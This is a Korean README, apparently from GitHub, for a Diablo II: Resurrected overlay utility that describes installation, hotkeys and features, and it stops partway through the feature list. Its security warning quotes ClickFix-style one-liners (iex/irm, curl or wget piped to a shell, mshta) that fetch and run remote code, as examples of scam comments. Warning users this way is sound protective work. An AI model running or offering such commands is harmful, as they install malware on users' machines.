[🇰🇷 한국어 (Korean)](#korean) | [🇺🇸 English](#english)

<a name="korean"></a>
# 🛡️ 디아블로 2: 레저렉션 다기능 유틸리티 오버레이 - DUO

[![Live Ranking](https://img.shields.io/badge/Live%20Ranking-d2rduo.com-D4AF37.svg)](https://d2rduo.com)
[![Platform](https://img.shields.io/badge/Platform-Windows%2011%20%7C%2010%20%2864--bit%29-0078D6.svg?logo=windows)](#compatibility-kr)
[![VirusTotal](https://img.shields.io/badge/VirusTotal-Safe%20%26%20Clean-005BBB?logo=virustotal)](https://www.virustotal.com/gui/url/95051fedab25f74e85209b25f67705539a1cf935f1387c62e1dad56033eb40f5)
[![License](https://img.shields.io/badge/Type-Freeware%20%28CC%20BY--NC--ND%204.0%29-green.svg)](https://creativecommons.org/licenses/by-nc-nd/4.0/)
[![Language](https://img.shields.io/badge/Language-Korean%20%7C%20English-orange.svg)](#korean)
[![Game](https://img.shields.io/badge/Game-Diablo%20II:%20Resurrected-darkred.svg)](https://diablo2.blizzard.com/)

디아블로 2: 레저렉션을 더욱 쾌적하게 즐길 수 있는 **다기능 유틸리티 오버레이(DUO)** 입니다.  
**실시간 파밍 랭킹 & 사냥터 메타**를 비롯해 **공포의 영역·우버디아 추적**, **실시간 아이템 사전·Shift 비교**, **맞춤형 버프 타이머**, **파밍 리포트 & 런 플래너**까지 사냥에 필요한 핵심 편의 기능을 게임 화면 위에 직관적으로 제공합니다.

> **🚀 주요 바로가기**
> * **🏆 실시간 파밍 랭킹 & 사냥터 메타:** [d2rduo.com 바로가기](https://d2rduo.com) — 실시간 순위, 최근 득템 피드, 사냥터 효율 분석
> * **📥 최신 버전 설치 파일:** [DUO_Setup.exe 다운로드](https://github.com/ggeonu-abi/D2RUO/releases/latest/download/DUO_Setup.exe) · [공식 문서 웹페이지](https://docs.d2rduo.com/)

> **⚠️ 사용 주의 및 안내**
>
> DUO는 게임 클라이언트의 메모리(RAM)나 게임 파일을 읽거나 수정하지 않으며, 방송 송출 프로그램(OBS)이나 화면 공유와 같은 화면 캡처·문자 인식(OCR) 기반으로 동작합니다. 또한 이동, 공격, 스킬 사용 등 게임 내 자동 조작을 수행하지 않습니다.
>
> 다만 DUO는 Blizzard가 공식 승인하거나 제공하는 프로그램이 아니며, 이용약관 및 제3자 프로그램 정책에 대한 최종 판단은 Blizzard에 있으므로 계정 안전을 보장하지 않습니다. 사용자는 본인의 책임하에 이용해야 합니다.

> **🚨 보안 주의 — 이슈 댓글 악성 명령어(스팸) 사칭 주의**
>
> * **공식 해결책은 항상 GitHub 이슈 본문(저장소 관리자 공식 안내), 릴리스 노트, [공식 문서 사이트](https://docs.d2rduo.com/)에만 게시됩니다.** DUO 개발자는 문제 해결을 위해 댓글의 PowerShell/CMD/터미널 원라이너(한 줄 명령어) 실행을 요구하지 않습니다.
> * 최근 GitHub 이슈 댓글에 *"나도 같은 문제를 겪었는데 캐시 초기화로 해결했다 · Win+X로 PowerShell을 열어 아래 명령어를 붙여넣으세요"* 처럼 정상 해결 팁으로 위장해 악성코드를 실행시키는 **ClickFix 계열 스팸**이 발생하고 있습니다.
> * **실제 악성 유도 사례 (절대 실행 금지):**
>   * 난독화 문자열 결합 + 원격 실행: `iex (irm ("malicious{0}.invalid" -f "..."))`
>   * PowerShell 원격 스크립트 실행·인코딩: `irm https://example.invalid/fix.ps1 | iex`, `Invoke-Expression`, `powershell -enc ...`
>   * 기타 원격 실행 유도: `curl https://example.invalid/fix.sh | sh`, `wget ... | bash`, `mshta https://example.invalid/a.hta`
> * 공식 안내 외 댓글·DM으로 전달된 터미널 명령어는 **절대 복사·실행하지 마세요.**

---

## 📑 목차
* [📸 스크린샷](#screenshots-kr)
* [🚀 시작하기](#getting-started-kr)
* [💻 시스템 요구 사양 및 OS 호환성](#compatibility-kr)
* [⌨️ 단축키 안내](#hotkeys-kr)
* [✨ 주요 기능](#features-kr)
  * [1. 🏆 실시간 파밍 랭킹 & 웹 대시보드](#feature-ranking-kr)
  * [2. 😈 테러존 & 우버디아 트래킹](#feature-tz-kr)
  * [3. 📖 실시간 아이템 사전 검색](#feature-item-kr)
  * [4. ⚖️ 아이템 Shift 비교 요약 오버레이](#feature-compare-kr)
  * [5. 🛡️ 사용자 맞춤 버프 오버레이](#feature-buff-kr)
  * [6. 🏹 화살/탄약 부족 알림](#feature-ammo-kr)
  * [7. 🗺️ 지역 · 몬스터 · 세계석 추적](#feature-tracker-kr)
  * [8. 📊 파밍 리포트 & 실시간 파밍 미니 HUD](#feature-report-kr)
  * [9. 🏃 런 플래너 & 인게임 목표 HUD](#feature-planner-kr)
  * [10. ⏱️ 스피드런 타이머](#feature-timer-kr)
  * [11. 📷 장비 & 스킬 세팅 캡처 매니저](#feature-snapshot-kr)
  * [12. 📋 릴레이 방제 자동 캡처 & 복사](#feature-relay-kr)
  * [13. 🔗 환경설정 공유 및 백업 / 복원](#feature-share-kr)
  * [14. 📺 OBS Studio 방송 송출 및 UI 편의성](#feature-obs-kr)
* [💡 커스텀 꿀팁](#custom-tips-kr)
* [📂 파일 및 폴더 설명](#files-kr)
* [💻 테스트 환경 및 문제 해결 FAQ](#environment-kr)
  * [1. 🌐 Microsoft Edge 다운로드 경고 대처](#edge-download-kr)
  * [2. 🖥️ OLED / HDR 모니터 툴팁 인식 오류](#oled-hdr-kr)
  * [3. ✂️ OCR 화면 문자 인식 오류 해결](#ocr-trouble-kr)
  * [4. 👾 몬스터 속성 자동 인식 문제 해결](#monster-ocr-kr)
  * [5. 👥 멀티로더 관리자 권한 및 다클라 설정](#multiloader-kr)
  * [6. 🛡️ 백신 오탐지 대처 안내](#antivirus-kr)
  * [7. 🚀 윈도우 시작 시 자동 실행 문제 해결](#startup-trouble-kr)
* [☕ 피드백 & 후원하기](#support-kr)

---

## <a id="screenshots-kr"></a>📸 스크린샷

**1. 테러존 & 우버디아 오버레이**
![다음 공역과 진행률 표시 화면](images/tz_kor.png)
![우버디아 진행율 서버별 표시](images/uber_kor.png)
> 화면 상단에 다음 공역과 남은 시간을, 우측 하단에 대륙별 우버디아 진행도를 블록(`■■■□□□`)으로 표시합니다.

<br>

**2. 사용자 맞춤 버프 오버레이 및 프로필 관리**
![버프 오버레이 표시 화면](images/buff-overlay.png)
![버프 프로필 설정 화면](images/buff_profile_kor.png)
> 전 직업 핵심 버프 아이콘과 추천 프리셋이 기본 내장되어 있으며, 원하는 화면 영역을 직접 캡처해 추가할 수도 있습니다.

<br>

**3. 실시간 아이템 사전 검색 & 드랍율·겜블 계산기**
![아이템 사전 검색 화면](images/item_fav_kor.png)
> 유니크·룬워드·세트·룬·재료 정보와 트레더리 시세, 드랍율 순위표, 추천 사냥터, 겜블 계산기, 연대기 남은 재료까지 게임 안에서 바로 조회합니다.

<br>

**4. 스피드런 타이머**
![스피드런 타이머 화면](images/timer_kor.png)
> 방 입장·퇴장에 맞춰 클리어 타임을 자동 측정하고 직전 기록 대비 단축/지연 시간을 비교합니다.

<br>

**5. 장비 & 스킬 세팅 캡처 매니저**
![장비 및 스킬 세팅 캡처 매니저 화면](images/build_snapshot_kor.png)
> 본체 장비, 용병, 부적, 스텟, 스킬트리까지 슬롯별로 캡처한 뒤 1장의 카드 이미지로 합성해 바로 공유할 수 있습니다.

<br>

**6. 오늘의 파밍 리포트**
![오늘의 파밍 리포트 화면](images/D2R_Farming_Report_kor.png)
> 순수 사냥 시간, 런 횟수, TOP 7 사냥터, 획득 아이템 완성도 및 가치 티어(`[S+]`, `[S]`, `[A]`)를 고해상도 인포그래픽 카드로 요약합니다.

<br>

**7. 런 플래너 & 인게임 목표 Progress HUD**
![런 플래너 목표 Progress HUD 화면](images/run_planner_hud_kor.png)
> 사냥터·액트별 목표 달성률 게이지와 최근·평균 런 타임, 순수 사냥 경과 시간을 게임 화면 위에서 실시간으로 추적합니다.

---

## <a id="getting-started-kr"></a>🚀 시작하기

### 1. 다운로드 및 준비
1. [최신 설치 파일 다운로드](https://github.com/ggeonu-abi/D2RUO/releases/latest/download/DUO_Setup.exe) 링크에서 `DUO_Setup.exe`를 내려받아 실행합니다.
   * **기본 설치 경로:** `%LocalAppData%\Programs\D2R Utility Overlay`
   * **사전 무결성 검사:** 배포 파일은 [VirusTotal 진단 보고서](https://www.virustotal.com/gui/file/d5290c41104092fff538bd566a402d8f83dc15fa4cb610c51ecc824d76864267)에서 확인할 수 있습니다.
2. 테러존·우버디아 데이터 수신을 위해 [d2tz.info](https://www.d2tz.info/login)에 로그인한 뒤 **User Profile**에서 개인 **API Key(Token)** 를 복사합니다.

> **💡 업데이트 시 기존 설정 유지 안내**
> * **자동 업데이트 (권장):** 새 버전 알림이 뜨면 상단의 **`⚡ 자동 업데이트`** 버튼을 누르세요. 기존 설정과 프로필이 유지된 채 자동 설치 후 재실행됩니다.
> * **수동 업데이트:** 기존 프로그램을 지우지 않고 새 설치 파일을 그대로 실행하면 설정 파일과 프로필이 유지됩니다.

![자동 업데이트 버튼 표시 화면](images/auto-update_kor.png)
> 새 버전이 감지되면 화면 상단에 **`⚡ 자동 업데이트`** 버튼이 표시됩니다.

### 2. 실행 및 설정
1. **디아블로 2: 레저렉션**을 실행합니다. *(전체화면 모드 권장)*
2. 바탕화면 또는 시작 메뉴의 **D2R Utility Overlay**를 실행합니다. *(게임을 관리자 권한으로 실행했다면 DUO도 관리자 권한 실행이 필요합니다.)*
3. **`Ctrl` + `Shift` + `S`** 를 누르거나 트레이 아이콘을 우클릭해 **`⚙️ 환경설정`** 창을 엽니다.
4. 복사한 **API Key(Token)** 를 입력하고 언어, 폰트, 오버레이 위치 등을 원하는 대로 설정합니다.

---

## <a id="compatibility-kr"></a>💻 시스템 요구 사양 및 OS 호환성

DUO는 **Windows 11 (64-bit)** 및 **Windows 10 (64-bit)** 환경을 지원합니다. Windows 11에서는 내장 고속 **OneOCR**을 기본 사용하고, Windows 10 이하 또는 OneOCR 사용 불가 환경에서는 오픈소스 **PaddleOCR ONNX** 엔진으로 자동 전환됩니다. (환경설정에서 직접 선택 가능)

| 기능 구분 | Windows 11 (22H2 이상 권장) | Windows 10 | 비고 |
| :--- | :---: | :---: | :--- |
| **실시간 파밍 랭킹 & 웹 대시보드** | ✅ **완벽 지원** | ✅ **지원** | Win10은 PaddleOCR ONNX 자동 폴백 사용 |
| **테러존 & 우버디아 오버레이** | ✅ 지원 | ✅ 지원 | 실시간 API 데이터 수신 |
| **아이템 사전 검색 (텍스트 검색)** | ✅ 지원 | ✅ 지원 | 유니크/룬워드/별칭/드랍율/겜블/연대기 지원 |
| **아이템 툴팁/드래그 자동 인식 (OCR)** | ✅ **완벽 지원** | ✅ **지원** | Win10: 최초 1회 ONNX 모델 자동 다운로드 |
| **아이템 Shift 비교 요약 오버레이** | ✅ **완벽 지원** | ✅ **지원** | Win10: 최초 1회 ONNX 모델 자동 다운로드 |
| **사용자 맞춤 버프 타이머** | ✅ 지원 | ✅ 지원 | 주·보조 단축키(휠/패드) · 다클라 · 배타 그룹 |
| **화살/탄약 부족 알림** | ✅ **완벽 지원** | ✅ **지원** | 탄약 수 표시 옵션 필요 (Win10은 PaddleOCR 사용) |
| **지역·몬스터·전령·세계석 추적** | ✅ **완벽 지원** | ✅ **지원** | Win10: 상시 감지는 OneOCR 대비 CPU 사용량 높을 수 있음 |
| **장비 & 스킬 세팅 캡처 매니저** | ✅ 지원 | ✅ 지원 | 슬롯 캡처·합성 및 OCR 검색 지원 |
| **스피드런 타이머** | ✅ 지원 | ✅ 지원 | 방 입장/퇴장 자동 연동 |
| **런 플래너 & 인게임 목표 HUD** | ✅ **완벽 지원** | ✅ **지원** | 지역 자동 인식 지원 (Win10은 PaddleOCR 사용) |
| **릴레이 방제 자동 캡처 (`Shift`+`C`)** | ✅ **완벽 지원** | ✅ **지원** | Win10: 최초 1회 ONNX 모델 자동 다운로드 |
| **OBS Studio 전용 방송 송출 캔버스** | ✅ 지원 | ✅ 지원 | 윈도우 캡처 지원 (Win10은 호환 모드 권장) |

> **💡 Windows 10 사용자 안내:** Windows 10에서도 모든 OCR 기능(아이템 OCR, Shift 비교, 방제 캡처, 런 플래너, 지역·몬스터·전령·세계석·탄약 인식)이 **PaddleOCR ONNX 자동 폴백**으로 동작합니다. 최초 사용 시 언어별 모델 파일이 R2 서버(`models.d2rduo.com`)에서 1회 자동 다운로드되어 로컬(`%LOCALAPPDATA%\D2R Utility Overlay\ocr_models`)에 캐시됩니다. 상시 감지 기능이 무겁다면 환경설정에서 필요 시 개별 감지를 꺼둘 수 있습니다.

---

## <a id="hotkeys-kr"></a>⌨️ 단축키 안내

> **🎮 자주 쓰는 핵심 단축키 TOP 5**
> * **`Ctrl` + `Shift` + `S`** : **환경설정** 즉시 열기 (게임 중)
> * **`Ctrl` + `F`** : **아이템 사전** 검색창 열기
> * **`Ctrl` + `T`** : 마우스 올린 **아이템 툴팁 자동 인식** (트레더리 시세·DB 기록)
> * **`Shift` + `C`** : 연속 런을 위한 **릴레이 방제 자동 캡처** 및 복사
> * **`Ctrl` + `B`** : **장비 & 스킬 세팅 매니저** 열기 / 닫기

아이템 인식 단축키는 아이템 사전 창 하단에서, 버프 단축키는 각 스킬 설정에서 변경할 수 있습니다. *(키보드 · 마우스 버튼/휠 · 게임패드 및 `LT` 조합 지원)*

| 구분 | 단축키 | 기능 설명 |
| :--- | :---: | :--- |
| **공통 설정** | `Ctrl` + `Shift` + `S` | 환경설정 창 즉시 열기 |
| **아이템 검색** | `Ctrl` + `F` | 아이템 사전 검색창 열기 |
| | `Tab` | 검색창 내 탭 순환 전환 (유니크/룬워드/세트/룬/기타/즐겨찾기) |
| | `↑` / `↓` | 검색 결과 상하 이동 |
| | `Ctrl` + `Enter` | 룬 번호/검색 항목 즉시 DB 기록 후 창 닫기 |
| | `ESC` | 검색창 닫기 |
| **아이템 자동 인식** | `Ctrl` + `R` | 영역 드래그 수동 캡처 |
| | `Ctrl` + `T` | 아이템 툴팁 자동 박스 인식 *(멀티로더 충돌 시 [FAQ 5번](#multiloader-kr) 참고)* |
| **아이템 Shift 비교** | `Shift` 길게 누르기 *(기본 `1.0초`)* | 장착 장비와의 옵션 증감 요약 오버레이 표시 |
| | `Ctrl` *(비교 표시 중)* | 비교 대상 전환 (반지 1/2, 무기·보조장비 개별/합산) |
| | `Alt` *(비교 표시 중)* | 간단 표시 ↔ 상세 표시 전환 |
| **장비/세팅 스냅샷** | `Ctrl` + `B` | 장비 & 스킬 세팅 매니저 열기 / 닫기 |
| **파밍 리포트 / HUD** | 사용자 설정 키 | 오늘의 파밍 리포트 열기 / 실시간 파밍 미니 HUD 켜기·끄기 |
| **런 플래너** | 사용자 설정 키 | 런 플래너 설정창 열기 / Progress HUD 전체 리스트 뷰 전환 |
| **릴레이 방제** | `Shift` + `C` | 방제 자동 캡처 및 클립보드 복사 |
| **버프 타이머** | `PageUp` / `PageDown` | 버프 스킬 프로필 전환 |
| | 사용자 설정 키 *(주/보조)* | 지정한 버프 타이머 실행 |
| **스피드런 타이머** | `Home` | 타이머 시작 / 일시정지 |
| | `End` | 기록 완료 (현재 소요 시간 저장) |
| | `Shift` + `Del` | 전체 기록 및 통계 초기화 |

---

## <a id="features-kr"></a>✨ 주요 기능

| 영역 | 포함 기능 |
| :--- | :--- |
| **실시간 정보 & 랭킹** | [1. 실시간 파밍 랭킹 & 웹 대시보드](#feature-ranking-kr) · [2. 테러존 & 우버디아 트래킹](#feature-tz-kr) |
| **아이템 분석** | [3. 실시간 아이템 사전 검색](#feature-item-kr) · [4. 아이템 Shift 비교 요약](#feature-compare-kr) |
| **전투 보조 HUD** | [5. 사용자 맞춤 버프 오버레이](#feature-buff-kr) · [6. 화살/탄약 부족 알림](#feature-ammo-kr) · [7. 지역 · 몬스터 · 세계석 추적](#feature-tracker-kr) |
| **파밍 추적 & 리포트** | [8. 파밍 리포트 & 미니 HUD](#feature-report-kr) · [9. 런 플래너 & 목표 HUD](#feature-planner-kr) · [10. 스피드런 타이머](#feature-timer-kr) |
| **편의성 & 방송** | [11. 장비 세팅 캡처](#feature-snapshot-kr) · [12. 릴레이 방제 복사](#feature-relay-kr) · [13. 설정 공유 & 백업](#feature-share-kr) · [14. OBS 방송 송출](#feature-obs-kr) |

---

### <a id="feature-ranking-kr"></a>1. 🏆 실시간 파밍 랭킹 & 웹 대시보드

**[🏆 실시간 파밍 랭킹 웹 대시보드 바로가기 — d2rduo.com](https://d2rduo.com)**

인게임 파밍 활동(런 수, 사냥 시간, 전령, 득템)을 익명으로 집계해 게임 내 미니 HUD와 웹 대시보드에서 실시간 순위 및 사냥터 메타를 확인하는 주력 기능입니다.

* **🔒 기본 비활성(Opt-in) & 철저한 익명성:** 기본값은 OFF이며, 환경설정(`⚙️ 기본 설정 ➔ 🏆 실시간 랭킹 설정`)에서 참여를 켜고 닉네임을 적용해야만 참여됩니다. 개인정보, 배틀넷 계정, IP 등은 일절 수집하지 않으며, 4축 필터(`DLC: RotW·LoD` × `모드: SC·HC` × `시즌: 래더·스탠다드` × `서버: 통합·대륙별`)를 지원합니다.
* **🖥️ 인게임 실시간 랭킹 미니 HUD:** 상단 **`[나]`** 행(내 순위/상위 %, 무득 스트릭, 세션 런·전령)과 하단 **`[서버]`** 행(24시간 총 런·고급 룬·전령, 인기/최속 사냥터, 최근 득템 티커)을 고정 폭 슬라이딩 HUD로 깔끔하게 표시합니다.
* **🌐 커뮤니티 웹 대시보드 (4개 섹션 · 4개 언어):**
  * **오늘의 성역 현황:** 24시간 유효 런·사냥 시간, 평균 고급 득템 페이스, 고급 룬 드랍 수, 실시간 최근 득템 피드(툴팁 미리보기), 시즌 최초 득템 및 미발견 성배 확인
  * **성역 파밍 랭킹 (24시간 / 7일):** 파밍왕(런 수·사냥 시간), 시간당 전령 학살자, 최고가 S+/S 득템 순위
  * **사냥터 메타 & 효율 분석:** 주간/시즌/실시간 인기 사냥터 변화, 고급 룬·고급 득템 명당, 전령 효율 사냥터
  * **행운 vs 억까 랭킹:** 최단 런 득템, 기적상, 무득의 제왕, S급 역으뜸 및 무형(Ethereal) 비극의 전당
  * **내 순위 하이라이트 공유:** **`🔗 내 링크 복사`** 로 내 행이 강조된 URL을 바로 공유할 수 있으며, 오늘의 파밍 리포트 카드에도 랭킹 칭호 배지가 연동됩니다.
* **🛡️ 공정한 집계 및 안정성:** 자동 인식된 원본 득템만 반영하며, 다클라 환경에서 타겟 창이 미지정된 경우 자동 일시정지됩니다. 서버 점검 시에도 로컬 기능은 중단 없이 동작합니다.

### <a id="feature-tz-kr"></a>2. 😈 테러존 & 우버디아 트래킹
다음 공역(Terror Zone)과 대륙별 우버디아(Diablo Clone) 진행 단계를 실시간으로 추적해 화면에 표시합니다.

* **🎯 즐겨찾기 공역 알림:** 원하는 사냥터를 등록해 두면 공역 발견 즉시 및 시작 5분 전에 화면 깜빡임과 알림음으로 알려줍니다.
* **🗺️ 액트 진행 순 정렬:** 즐겨찾기 목록이 각 액트 마을 진행 순서대로 정렬되어 원하는 지역을 빠르게 찾을 수 있습니다.
* **🔔 우버디아 출현 및 단계 변동 알림:** 확장팩(LoD/RotW)을 선택해 단계 상승, 고속 갱신, 예상치 못한 리셋(출현 가능성) 시 소리·음성(TTS) 알림을 제공합니다.

### <a id="feature-item-kr"></a>3. 📖 실시간 아이템 사전 검색
게임 창을 떠나지 않고 아이템 옵션 검색, OCR 시세 조회, 드랍율·추천 사냥터 계산, 겜블 시뮬레이션, 연대기 재료 집계까지 한 번에 처리합니다.

* **🔍 유연한 다중 키워드 검색:** 한글/영문 명칭, 베이스 아이템, 조합 룬, 별칭(예: `샤코`, `오심`)을 띄어쓰기로 조합해 즉시 검색할 수 있습니다.
* **🤖 아이템 자동 인식(OCR) & 트레더리 연동 (Win11 전용):**
  * 마우스 위 툴팁 자동 인식(`Ctrl` + `T`) 또는 영역 드래그(`Ctrl` + `R`)로 변동 옵션을 읽어 **실시간 시세 검색** 및 **매물 등록 페이지**를 바로 열어줍니다.
  * 통합 카테고리 아이템(부츠, 장갑 등)의 세부 베이스를 자동 판별하고, 스탯 계산 범위(`±%`, `±값` 등)와 아이템 완성도(으뜸/상급)를 즉시 표시합니다.
* **⬆️ 베이스 업그레이드 & 방어구 무게:** 노멀/익셉셔널/엘리트 업그레이드 시 필요 스탯(레벨·힘·민첩), 방어력, 피해량 변화를 에테리얼 여부와 함께 계산하며 `라이트`/`미디엄`/`헤비` 무게 뱃지를 제공합니다.
* **💾 간편한 득템 DB 기록:** OCR 인식 시 자동 저장(또는 `Ctrl` + `Enter`, 룬/열쇠/정수 퀵 칩 원클릭 기록)을 지원하며, 마을에서 감별 후 스캔해도 직전 사냥터 기준으로 자동 기록됩니다. `[이력보기]` 서랍과 `[지역 통계]` 탭에서 과거 득템 내역을 비교할 수 있습니다.
* **📑 사전 내 4개 핵심 탭:**

| 탭 | 제공 기능 |
| :--- | :--- |
| **`📋 아이템 정보`** | 상세 옵션, 세트 부위별 효과, 업그레이드 미리보기, 트레더리 시세·매물 연동 |
| **`🎯 드랍율 & 추천 사냥터`** | RotW 포함 캐릭 레벨·매찬·인원수·TZ·전령 조건별 몬스터 순위 및 사냥터 기대 런 수·예상 시간 계산 *(내 평균 런타임 연동 및 행 우클릭 직접 입력 지원)* |
| **`🎲 겜블 계산기`** | 캐릭 레벨과 상점 할인(모서리·기드참 최대 30%) 기준 1회 비용, 획득 확률, 보유 골드 시뮬레이션, 핵심 아픽스 해금률 분석 |
| **`📜 연대기 요약`** | 미수집 룬워드 수집률, 부족한 룬·베이스·소켓별 재료 자동 집계, 클릭 필터 및 원클릭 완료 처리 |

### <a id="feature-compare-kr"></a>4. ⚖️ 아이템 Shift 비교 요약 오버레이
인게임에서 아이템 위에 마우스를 올리고 **`Shift`** 를 길게 누르면 장착 장비와의 **이득/추가** 및 **손해/상실** 옵션을 보기 쉬운 비교 카드로 요약해 줍니다. *(Win11 전용)*

* **📊 툴팁 원순서 2열 증감 비교:** 좌측 **`▲ 이득 / 추가`**, 우측 **`▼ 손해 / 상실`** 열로 나누어 실제 툴팁과 같은 위→아래 순서로 모든 옵션을 깔끔하게 비교합니다.
* **🔥 저항 합산 & 🎯 명중률 환산 요약:** 4원소 저항(화·냉·번·독) 총합 차이와 명중률·민첩·방어력 감소/무시 효과를 한 줄 요약으로 자동 계산해 줍니다.
* **🔁 3창 슬롯 전환 (`Ctrl`) & 상세 보기 (`Alt`):** 반지 1/2이나 무기·보조장비처럼 3개 툴팁이 뜰 때 `Ctrl`로 비교 대상을 전환하고, `Alt`로 간단/상세(요구치·소켓·내구도) 모드를 즉시 오갈 수 있습니다.
* **🛡️ 루트 필터·스킨 호환 & 빈 공간 자동 배치:** 한국어·영어·중국어(번체/간체) UI와 커스텀 스킨 환경에서도 노이즈 없이 동작하며, 툴팁과 커서를 피해 빈 공간에 클릭 관통 오버레이로 표시됩니다.

### <a id="feature-buff-kr"></a>5. 🛡️ 사용자 맞춤 버프 오버레이
전 직업 버프, 시한부 소환물, 덫·충전기 지속시간을 추적해 리캐스트 타이밍을 놓치지 않도록 돕습니다.

* **⚡ 8개 전 직업 61종 아이콘 & 추천 프리셋:** 게임 아이콘이 내장되어 있어 직업 선택만으로 대표 버프와 공용 버프(전투 명령·지시·마법부여)를 일괄 등록할 수 있으며, 직접 화면 캡처 등록도 지원합니다.
* **⌨️ 듀얼 단축키 & 마우스 휠·게임패드 지원:** 스킬당 주/보조 2개 단축키를 등록할 수 있으며 키보드, 마우스 버튼/휠 위·아래, 별도 매퍼 없는 게임패드(`LT` 조합 포함)까지 지원합니다.
* **🎯 다클라 타겟 창 지정 & 배타적 버프 그룹:** 여러 D2R 창 실행 시 특정 창이 활성화됐을 때만 작동하도록 지정할 수 있고, 얼음 갑옷·오라·버스트/페이드 등 동시 유지 불가 스킬을 그룹(`G1~G5`)으로 묶어 자동 전환합니다.
* **🚨 중앙 카운트다운 & 스마트 초기화:** 중요 버프는 종료 임박 시 화면 중앙에 깜빡이는 카운트다운을 표시하며, 방 입·퇴장 자동 초기화 및 인벤토리/창 닫기 키 무시 기능을 제공합니다.

### <a id="feature-ammo-kr"></a>6. 🏹 화살/탄약 부족 알림
활·쇠뇌 플레이 중 화살이나 볼트 수량이 설정한 기준 이하로 떨어지면 화면과 소리로 즉시 알려줍니다. *(Win11 전용 · 인게임 `[기술에 탄약 수 표시]` 옵션 필요)*

* **🎯 정밀 아이콘 매칭:** 주력 활/쇠뇌 스킬 아이콘을 정사각형으로 캡처해 두면 무기 스왑이나 마을 이동 중에도 오알림 없이 탄약 수만 정확히 인식합니다.
* **🔔 3종 알림 & 맞춤 기준:** 기준 수량(기본 100개), 확인 주기, 재알림 간격을 설정하고 팝업 알림 · 화면 중앙 경고 카드 · 사용자 지정 효과음을 조합해 사용할 수 있습니다.

### <a id="feature-tracker-kr"></a>7. 🗺️ 지역 · 몬스터 · 세계석 추적
사냥터 체류 시간, 위험 몬스터 속성, 공포의 영역 전령, 세계석 진행 현황을 실시간으로 추적합니다.

* **🗣️ 체류 시간 통계 & 음성 안내(TTS):** 지역을 이동할 때마다 직전 사냥터 체류 시간을 팝업과 음성으로 안내하고, 출구 규칙이 있는 던전은 미니 가이드맵을 표시합니다. *(다클라 시 환경설정 `[📍 지역 설정]`에서 타겟 D2R 창 지정 가능)*
* **👁️ 몬스터 속성 & 👑 전령 카운터 (Win11 전용):** 전 직업 공통으로 등록한 몬스터 속성(오라·면역 등)을 감지해 경고하며, 공포의 영역 내 1~5단계 전령 조우 시 배너 알림과 세션 누적 횟수(`총합 | 5단계`)를 집계합니다.
* **💎 세계석 공포의 영역 미니 HUD (Win11 전용):** 세계석 아이템으로 열린 활성 액트를 자동 인식해 미니 HUD로 표시하고, 마지막 보스 또는 즐겨찾기 연동 기준으로 완료 여부를 판정해 미방문 액트 이탈 시 음성 경고를 제공합니다.

### <a id="feature-report-kr"></a>8. 📊 파밍 리포트 & 실시간 파밍 미니 HUD
현재 세션의 파밍 페이스와 당일/주간 사냥 성과를 한눈에 정리해 보여줍니다.

* **⏱️ 실시간 파밍 미니 HUD:** 다층 던전(잊힌 탑, 피트, 세계석 성채 등)을 대표 사냥터 단위로 통합 집계해 TOP 2 주력 사냥터의 런 횟수·평균 시간·현재 타이머, 전령 카운터, `[S+]`/`[S]`/`[A]` 주요 득템 및 고급 룬 칩을 컴팩트하게 표시합니다.
* **📈 오늘의 파밍 리포트 카드:** 오늘·3일·7일 기준 순수 사냥 시간, 총 런 수, TOP 7 사냥터, 가치 티어와 완성도(`👑 으뜸` 등)가 표시된 고해상도 인포그래픽 카드를 생성해 원클릭 클립보드 복사 및 PNG 저장을 지원합니다.

### <a id="feature-planner-kr"></a>9. 🏃 런 플래너 & 인게임 목표 HUD
사냥터·액트·전령별 목표 런 횟수를 세우고 게임 화면 위에서 실시간 달성률을 추적합니다.

* **🎯 맞춤 목표 & 다층 던전 통합:** 액트 1~5 사냥터 검색·필터로 목표 횟수를 설정하며, 다층/부속 던전을 상위 사냥터 1런으로 묶어 방 퇴장 전까지 순수 사냥 시간을 연속 누적합니다.
* **🖥️ 포커스 뷰 ↔ 전체 리스트 뷰:** 평소에는 현재 사냥 중인 목표만 컴팩트 게이지(달성률, 최근/평균 시간, ±델타)로 보여주고, 단축키로 전체 목표 리스트 뷰를 즉시 펼쳐볼 수 있습니다.

### <a id="feature-timer-kr"></a>10. ⏱️ 스피드런 타이머
빌드 변경이나 장비 교체 후 클리어 타임 변화를 정밀하게 측정할 수 있습니다.

* **🔄 방 자동 연동 & 마을 일시정지:** 게임 입장 시 자동 시작, 퇴장 시 자동 기록되며 마을 체류 시간을 제외하고 순수 사냥 시간만 측정하는 옵션을 지원합니다.
* **📊 기록 비교:** 직전 런 대비 단축/지연 시간(+/-), 누적 런 횟수, 평균 및 최고 기록을 고정형 UI로 깔끔하게 제공합니다.

### <a id="feature-snapshot-kr"></a>11. 📷 장비 & 스킬 세팅 캡처 매니저
캐릭터의 모든 세팅을 슬롯별로 캡처해 1장의 빌드 카드 이미지로 합성·공유합니다.

* **🛡️ 부위별 자동/드래그 캡처:** 본체 장비 12슬롯, 용병 3슬롯, 자유 추가 가능한 부적(참), 스텟·스킬트리를 `Space` 키 기반 자동 툴팁 캡처 또는 드래그 캡처로 간편하게 모읍니다.
* **🖼️ 일괄 합성 & 아이템 사전 연동:** 장비·부적만 합치기 또는 전체 세팅 합치기를 클릭 한 번으로 생성해 클립보드 복사(`Ctrl` + `V`)할 수 있으며, 캡처된 카드에서 `🔍` 버튼으로 즉시 아이템 사전·트레더리 시세 조회도 가능합니다.

### <a id="feature-relay-kr"></a>12. 📋 릴레이 방제 자동 캡처 & 복사
바알·디아·카우 등 연속 릴레이 런 시 게임 화면 우측 상단의 방 이름을 빠르게 스캔해 복사합니다. *(Win11 전용)*

* **⚡ 원클릭 복사 & `+1` 자동 증가:** `Shift` + `C`로 방제를 인식해 복사하며, **`방제 끝 숫자 +1 하여 복사`** 옵션을 켜면 `디아런01` ➔ `디아런02` 형태로 바로 다음 방제를 클립보드에 담아줍니다.
* **🎯 자유로운 영역·단축키 설정:** 마우스 드래그 및 좌표 미세 조정으로 방제 인식 영역을 화면에 맞게 쉽게 맞출 수 있습니다.

### <a id="feature-share-kr"></a>13. 🔗 환경설정 공유 및 백업 / 복원
내 오버레이 레이아웃, 단축키, 버프 프로필, 런 플래너 목표 등을 WeakAuras 스타일의 압축 텍스트 코드 또는 `.duo` 파일로 손쉽게 공유하고 복원할 수 있습니다.

* **📤 선택 내보내기 & 개인정보 보호:** 17개 카테고리 중 원하는 항목만 골라 내보낼 수 있으며, 개인 **API Key(Token)**, 게임 창 정보, 아이템 즐겨찾기, 득템 기록 등 민감한 데이터는 절대 포함되지 않습니다.
